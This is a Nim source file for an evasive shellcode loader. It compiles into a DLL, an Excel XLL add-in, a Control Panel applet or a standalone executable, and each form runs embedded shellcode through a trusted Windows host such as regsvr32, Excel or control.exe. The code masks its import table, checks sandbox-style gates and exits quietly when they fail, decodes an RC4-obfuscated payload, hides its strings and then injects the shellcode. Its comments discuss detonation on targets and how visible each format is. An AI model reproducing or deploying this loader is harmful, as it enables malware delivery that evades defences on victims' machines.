## entry.nim — export surface + orchestration for the shellcode loader.
##
## One source, three delivery shapes selected by -d:format:<dll|xll|cpl>; each
## builds (via loader/sc/build.sh, mingw --app:lib) into a native x64 PE library
## that a benign host loads and calls through a well-known export:
##   * dll → DllRegisterServer (regsvr32 loader.dll) + a rundll32-style Start
##   * xll → xlAutoOpen (+ xlAutoClose / xlAddInManagerInfo) — Excel add-in
##   * cpl → CPlApplet (control.exe / Control_RunDLL) — Control Panel applet
##
## The shellcode is baked at compile time: -d:embed:<blob> staticReads a blob
## produced by pkg/loaderpack.Encode (RC4-masked, length-framed, disguise-wrapped)
## and recoverPayload (loader/nim/payload.nim) reverses it — the exact Go↔Nim
## decode contract the nim-loader already uses. RC4 here is OBFUSCATION, not
## confidentiality (the key ships in the loader).
##
## Flow on every entry point (one-shot): installCamouflage() → gatesPass() → (bail
## cleanly if a gate fails) → recoverPayload() → inject.run(). Nothing touches the
## shellcode until the gates pass, so an unintended environment just exits quietly.
##
## HONESTY: compile-/export-verified on this darwin build host (no Windows PE runs
## here) — NOT detonated. BYO shellcode only (a rascal→PIC stub is a separate
## rest-gap). See loader/sc/README.md.

import std/strutils
import ./gates
import ../nim/payload      ## recoverPayload / Disguise — the loaderpack decode contract
import ../nim/strobf       ## obf() — compile-time string obfuscation (-d:strobf)
import ../nim/camouflage   ## installCamouflage() — IAT camouflage (-d:camouflage)

when defined(windows):
  import ./inject

const
  rc4key {.strdefine.}       = "sync-mesh/loader/rc4/v1"
  embed {.strdefine.}        = ""
  disguiseHint {.strdefine.} = "raw"     ## raw | txt | json
  format {.strdefine.}       = "dll"     ## dll | xll | cpl

when embed.len == 0:
  {.warning: "sc loader built without -d:embed — no shellcode baked in (decode path only).".}
else:
  const embeddedArtifact = staticRead(embed)

var fired = false   ## one-shot guard: a format may expose more than one entry.

proc keyBytes(): seq[byte] =
  result = newSeq[byte](rc4key.len)
  for i, c in rc4key:
    result[i] = byte(c)

proc hintDisguise(): Disguise =
  case disguiseHint.toLowerAscii
  of "txt", "ipv4": dIPv4
  of "json": dJSON
  else: dRaw

proc detonate() =
  ## camouflage → gates → recover → inject. Never raises; any failure is a quiet
  ## no-op (the host application keeps running).
  if fired: return
  fired = true
  installCamouflage()
  if not gatesPass():
    return
  when embed.len == 0:
    return
  else:
    var sc: seq[byte]
    try:
      sc = recoverPayload(embeddedArtifact, keyBytes(), hintDisguise())
    except CatchableError:
      return
    if sc.len == 0: return
    when defined(windows):
      discard inject.run(sc)
    else:
      # Host smoke build: prove the decode contract without executing anything.
      stdout.write(obf("sc: recovered ") & $sc.len & obf(" bytes\n"))

when defined(windows):
  when format == "exe":
    # STANDALONE EXECUTABLE. There is no host application to be called by, so
    # detonation happens at module init and that is the whole point — and the
    # whole cost. The other three formats borrow an existing, expected process
    # (Excel, regsvr32, control.exe); this one creates a NEW unsigned process
    # whose only observable purpose is to allocate executable memory and jump
    # into it. It exists because the alternative is telling an operator to go
    # find a host application, which is worse advice than an honest warning.
    #
    # No window, no output, no argument parsing: anything printed would be one
    # more thing to explain on a target.
    detonate()

  elif format == "xll":
    # Excel calls xlAutoOpen after loading the XLL (outside loader lock).
    proc xlAutoOpen(): int32 {.exportc, dynlib, cdecl.} =
      detonate(); return 1
    proc xlAutoClose(): int32 {.exportc, dynlib, cdecl.} =
      return 1
    proc xlAddInManagerInfo(xAction: pointer): pointer {.exportc, dynlib, cdecl.} =
      return nil

  elif format == "cpl":
    const
      CPL_INIT     = 1'u32
      CPL_GETCOUNT = 2'u32
    # control.exe / Control_RunDLL call CPlApplet; detonate on the earliest msg.
    proc CPlApplet(hwndCPl: pointer, uMsg: uint32, lParam1, lParam2: int): int
        {.exportc, dynlib, stdcall.} =
      if uMsg == CPL_INIT:
        detonate(); return 1
      elif uMsg == CPL_GETCOUNT:
        return 1
      return 0

  else: # dll
    # regsvr32 loader.dll → DllRegisterServer (return S_OK=0). rundll32-style
    # Start lets `rundll32 loader.dll,Start` trigger it too. Both are OUTSIDE
    # loader lock, so spawning threads/processes from here is safe (we never
    # inject from DllMain).
    proc DllRegisterServer(): int32 {.exportc, dynlib, stdcall.} =
      detonate(); return 0
    proc DllUnregisterServer(): int32 {.exportc, dynlib, stdcall.} =
      return 0
    proc Start(hwnd, hinst: pointer, lpCmdLine: cstring, nCmdShow: int32)
        {.exportc, dynlib, stdcall.} =
      detonate()

else:
  when isMainModule:
    detonate()
